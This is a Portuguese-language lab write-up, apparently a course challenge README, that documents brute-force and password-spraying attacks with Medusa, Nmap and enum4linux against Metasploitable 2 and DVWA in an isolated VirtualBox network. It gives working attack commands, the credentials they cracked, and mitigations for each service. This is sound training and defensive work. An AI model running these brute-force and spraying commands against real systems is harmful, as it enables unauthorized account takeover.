# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático do desafio da **DIO**: simulação de ataques de força bruta em ambiente controlado (Kali Linux × Metasploitable 2 / DVWA), com documentação dos testes e recomendações de mitigação.

> ⚠️ **Aviso ético:** todos os testes foram feitos **exclusivamente** em máquinas virtuais próprias, isoladas em rede host-only. Executar essas técnicas contra sistemas sem autorização expressa é crime (no Brasil, Lei 12.737/2012 — art. 154-A do Código Penal).

---

## 📑 Sumário

1. [Objetivos](#-objetivos)
2. [Ambiente do laboratório](#-ambiente-do-laboratório)
3. [Estrutura do repositório](#-estrutura-do-repositório)
4. [Reconhecimento](#1️⃣-reconhecimento-com-nmap)
5. [Cenário 1 — Força bruta em FTP](#2️⃣-cenário-1--força-bruta-em-ftp)
6. [Cenário 2 — Formulário web (DVWA)](#3️⃣-cenário-2--automação-de-tentativas-no-dvwa)
7. [Cenário 3 — Password spraying em SMB](#4️⃣-cenário-3--password-spraying-em-smb)
8. [Resumo dos resultados](#-resumo-dos-resultados)
9. [Mitigações recomendadas](#️-mitigações-recomendadas)
10. [Lições aprendidas](#-lições-aprendidas)
11. [Referências](#-referências)

---

## 🎯 Objetivos

- Entender como funcionam ataques de força bruta e password spraying em serviços diferentes (FTP, Web e SMB);
- Usar o **Kali Linux** e o **Medusa** para auditoria de senhas em ambiente controlado;
- Validar os acessos obtidos e documentar cada etapa;
- Propor medidas de mitigação para cada vulnerabilidade encontrada.

---

## 🧪 Ambiente do laboratório

| Item | Detalhe |
|---|---|
| Hipervisor | Oracle VirtualBox |
| Atacante | Kali Linux — `192.168.56.102` (interface `eth1`; `eth0` fica em NAT para internet) |
| Alvo | Metasploitable 2 (inclui DVWA) — `192.168.56.101` |
| Rede | Host-only (`vboxnet0` — `192.168.56.0/24`), sem acesso à internet |
| Ferramentas | Medusa, Nmap, enum4linux, smbclient, ftp, Python 3 |

> Os IPs foram distribuídos pelo DHCP do adaptador host-only. No Kali usei dois adaptadores: o 1 em NAT (para `apt`) e o 2 em host-only (rede do ataque).

### Configuração da rede

1. VirtualBox → **Arquivo › Ferramentas › Gerenciador de Rede** → criar/confirmar o adaptador host-only `vboxnet0` (DHCP ativo).
2. Em cada VM: **Configurações › Rede › Adaptador 1** → *Conectado a:* **Placa de rede exclusiva de hospedeiro (host-only)** → `vboxnet0`.
3. Ligar as VMs e testar a conectividade:

```bash
ping -c 3 192.168.56.101
```

![Rede host-only](images/01-virtualbox-rede.png)

| Kali (`ip a`) | Metasploitable (`ifconfig eth0`) |
|---|---|
| ![IP Kali](images/02-ip-kali.png) | ![IP Metasploitable](images/02-ip-metasploitable.png) |

---

## 📁 Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── users.txt             # usuários comuns + usuários do Metasploitable
│   ├── passwords.txt         # senhas fracas mais comuns
│   ├── smb_users.txt         # 35 usuários enumerados via SMB
│   └── spray_passwords.txt   # poucas senhas para password spraying
├── scripts/
│   ├── lab_guard.sh          # trava: só aceita alvos na rede 192.168.56.0/24
│   ├── 01_recon.sh           # Nmap + enumeração SMB
│   ├── 02_ftp_bruteforce.sh  # Medusa no FTP
│   ├── 03_dvwa_web.sh        # Medusa no formulário do DVWA
│   ├── 04_smb_spray.sh       # Password spraying no SMB
│   └── dvwa_bruteforce.py    # versão em Python, para entender a lógica
└── images/                   # capturas de tela das evidências
```

Para usar os scripts:

```bash
chmod +x scripts/*.sh
./scripts/01_recon.sh 192.168.56.101
```

---

## 1️⃣ Reconhecimento com Nmap

Antes de atacar, é preciso saber **o que** está exposto.

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.101
```

Resultado obtido (Nmap 7.99):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

**Análise:** três superfícies de ataque para força bruta: FTP (21), aplicação web (80) e SMB (139/445).

![Nmap](images/03-nmap.png)

---

## 2️⃣ Cenário 1 — Força bruta em FTP

### Wordlists

Criei listas pequenas e direcionadas ([`users.txt`](wordlists/users.txt) e [`passwords.txt`](wordlists/passwords.txt)). Listas enormes como a `rockyou.txt` funcionam, mas em laboratório uma lista curta mostra melhor o conceito e termina em segundos.

Também é possível gerar listas na hora:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

### Ataque

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 6 -f
```

| Parâmetro | Função |
|---|---|
| `-h` | host alvo |
| `-U` / `-P` | arquivo de usuários / de senhas |
| `-M ftp` | módulo do protocolo |
| `-t 6` | 6 tentativas em paralelo |
| `-f` | para ao encontrar a primeira credencial válida no host |

Saída obtida (trecho):

```
2026-12-05 18:48:17 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (3 of 10, 2 complete) Password: msfadmin (7 of 15 complete)
2026-12-05 18:48:17 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

**Observação:** o ataque começou às 18:48:01 e achou a credencial às 18:48:17, ou seja, **cerca de 37 tentativas em 16 segundos**. Nenhuma delas gerou bloqueio ou atraso no servidor.

![Medusa FTP](images/04-medusa-ftp.png)

### Validação do acesso

```
$ ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:leonardo): msfadmin
331 Please specify the password.
Password:
230 Login successful.
ftp> ls
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
226 Directory send OK.
```

![Login FTP](images/05-ftp-login.png)

**Por que funcionou:** o FTP aceita tentativas ilimitadas, não tem bloqueio de conta, e a senha é igual ao nome de usuário. Além disso, o FTP trafega credenciais **em texto claro** — qualquer um na rede pode capturá-las com Wireshark.

---

## 3️⃣ Cenário 2 — Automação de tentativas no DVWA

### Preparação

1. Acessar `http://192.168.56.101/dvwa/login.php` e logar (`admin` / `password`).
2. Em **DVWA Security**, mudar o nível para **low**.
3. Abrir a página **Brute Force** e fazer uma tentativa errada para entender a requisição:

```
GET /dvwa/vulnerabilities/brute/?username=admin&password=teste&Login=Login
Resposta: "Username and/or password incorrect."
```

4. Copiar o cookie `PHPSESSID` (F12 › Application/Storage › Cookies) — a página só responde a uma sessão autenticada.

![DVWA low](images/06-dvwa-security-low.png)

### Ataque com Medusa (módulo `web-form`)

```bash
medusa -h 192.168.56.101 -u admin -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"incorrect" \
  -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=SEU_PHPSESSID" \
  -t 4 -f
```

| Opção do módulo | Função |
|---|---|
| `FORM` | caminho do formulário |
| `FORM-DATA` | método (`get`/`post`) e nomes dos campos de usuário e senha |
| `DENY-SIGNAL` | texto que indica **falha**; se não aparecer, a senha é considerada válida |
| `CUSTOM-HEADER` | envia o cookie de sessão e o nível de segurança |

Saída obtida (trecho):

```
2026-12-05 18:53:48 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: qwerty (5 of 15 complete)
2026-12-05 18:53:48 ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: password (6 of 15 complete)
2026-12-05 18:53:48 ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```

**Observação:** a senha foi encontrada na 6ª tentativa, **no mesmo segundo** em que o ataque começou. Como o `DENY-SIGNAL` foi bem escolhido, não houve falso positivo: só `password` foi marcada como válida.

### Alternativa em Python

Para entender o que o Medusa faz por baixo dos panos, escrevi o [`dvwa_bruteforce.py`](scripts/dvwa_bruteforce.py): ele envia uma requisição GET por senha e verifica se a mensagem de erro sumiu.

```bash
python3 scripts/dvwa_bruteforce.py 192.168.56.101 SEU_PHPSESSID wordlists/passwords.txt
```

> Neste laboratório o Medusa resolveu sozinho, então o script ficou como material de estudo e plano B.

![Medusa DVWA](images/07-medusa-dvwa.png)

### Validação

Login manual com `admin` / `password` na página Brute Force → **"Welcome to the password protected area admin"**.

![DVWA welcome](images/08-dvwa-welcome.png)

> 💡 **Teste extra:** repetindo o ataque no nível **high**, o DVWA passa a exigir um token anti-CSRF por requisição e adiciona atraso nas respostas — o ataque simples deixa de funcionar, o que mostra na prática o efeito das mitigações.

---

## 4️⃣ Cenário 3 — Password spraying em SMB

**Força bruta** = muitas senhas contra um usuário. **Password spraying** = **poucas** senhas comuns contra **muitos** usuários. É mais discreto e foge do bloqueio de conta, já que cada usuário recebe só uma ou duas tentativas.

### Enumeração de usuários

```bash
enum4linux -U 192.168.56.101
# ou
nmap -p 445 --script smb-enum-users 192.168.56.101
```

O Metasploitable permite **sessão nula** (conexão anônima): sem nenhuma credencial, o `enum4linux` listou **35 usuários** do sistema (`msfadmin`, `root`, `postgres`, `service`, `user`, `mysql`...). A lista gerada está em [`wordlists/smb_users.txt`](wordlists/smb_users.txt).

```bash
enum4linux -U 192.168.56.101 | grep -oP 'user:\[\K[^\]]+' | sort -u > wordlists/smb_users.txt
```

![enum4linux](images/09-enum4linux.png)

### Ataque

```bash
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/spray_passwords.txt -M smbnt -t 1
```

Saída obtida (trecho):

```
2026-12-05 18:58:53 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (17 of 35, 16 complete) Password: msfadmin (3 of 4 complete)
2026-12-05 18:58:53 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
2026-12-05 18:58:53 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: mysql (18 of 35, 17 complete) Password: password (1 of 4 complete)
```

**Observação:** cada usuário recebeu **no máximo 4 tentativas**, um número baixo o bastante para não disparar uma política de bloqueio comum (ex.: 5 falhas). Mesmo assim, 35 usuários × 4 senhas cobrem a rede inteira em poucos segundos, e a conta `msfadmin` caiu com acesso a `ADMIN$`.

![Medusa SMB](images/10-medusa-smb.png)

### Validação

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

```
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
```

O acesso foi confirmado. A saída também revela a versão exata do serviço, **Samba 3.0.20**, que o Nmap só identificou como "3.X - 4.X". Essa versão tem vulnerabilidades públicas conhecidas, o que reforça a importância de atualizar o serviço.

![smbclient](images/11-smbclient.png)

---

## 📊 Resumo dos resultados

| Serviço | Técnica | Credencial encontrada | Causa raiz |
|---|---|---|---|
| FTP (21) | Força bruta | `msfadmin:msfadmin` | Senha = usuário, sem limite de tentativas |
| Web/DVWA (80) | Automação de formulário | `admin:password` | Senha padrão, sem rate limit, sem CAPTCHA |
| SMB (445) | Enumeração + spraying | `msfadmin:msfadmin` | Sessão nula expõe usuários, sem bloqueio |

---

## 🛡️ Mitigações recomendadas

### Gerais
- **Política de senhas fortes**: mínimo de 12 caracteres, bloqueio de senhas vazadas/comuns e proibição de senha igual ao usuário;
- **MFA** sempre que possível;
- **Bloqueio de conta** temporário após N falhas (ex.: 5 tentativas → 15 min);
- **Monitoramento e alertas**: centralizar logs (SIEM) e alertar sobre muitas falhas de login de um mesmo IP ou contra muitos usuários (sinal típico de spraying);
- **Fail2ban** ou equivalente para banir IPs automaticamente;
- **Remover credenciais padrão** antes de colocar qualquer sistema em produção.

### FTP
- Substituir FTP por **SFTP/FTPS** (credenciais criptografadas);
- Desabilitar o serviço se não for necessário e restringir acesso por firewall/IP.

### Aplicação web
- **Rate limiting** por IP e por usuário;
- **CAPTCHA** após algumas falhas;
- **Token anti-CSRF** por requisição;
- Atraso progressivo nas respostas e mensagens de erro genéricas;
- **WAF** para identificar padrões de automação.

### SMB
- Bloquear **sessões nulas** (`restrict anonymous = 2` no Samba);
- Desabilitar **SMBv1** e exigir **SMB signing**;
- Nunca expor as portas 139/445 para a internet;
- Política de bloqueio de conta no domínio, com monitoramento de falhas distribuídas por vários usuários.

---

## 💡 Lições aprendidas

- **Reconhecimento vem primeiro**: o Nmap mostrou quais serviços valia a pena testar.
- **Wordlists pequenas e direcionadas** costumam ser mais eficientes do que listas gigantes, principalmente quando se conhece o contexto do alvo.
- **Enumeração multiplica o risco**: no SMB, a sessão nula entregou os nomes de usuário, e metade do trabalho do atacante já estava feita.
- **Validar é obrigatório**: o Medusa decide sucesso/falha por um sinal (ex.: `DENY-SIGNAL`). Um sinal mal escolhido gera falsos positivos, por isso cada credencial foi testada manualmente.
- **Mitigações funcionam**: o mesmo ataque que passa no DVWA *low* falha no *high*. Controles simples (rate limit, token, bloqueio) tornam a força bruta inviável.

---

## 📚 Referências

- [Kali Linux](https://www.kali.org/)
- [Medusa — Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 — Guia de exploração (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2-exploitability-guide/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- [MITRE ATT&CK T1110 — Brute Force](https://attack.mitre.org/techniques/T1110/)

---

👤 **Autor:** _Seu Nome_ — [LinkedIn](https://linkedin.com/in/seu-perfil) · [DIO](https://www.dio.me/users/seu-usuario)
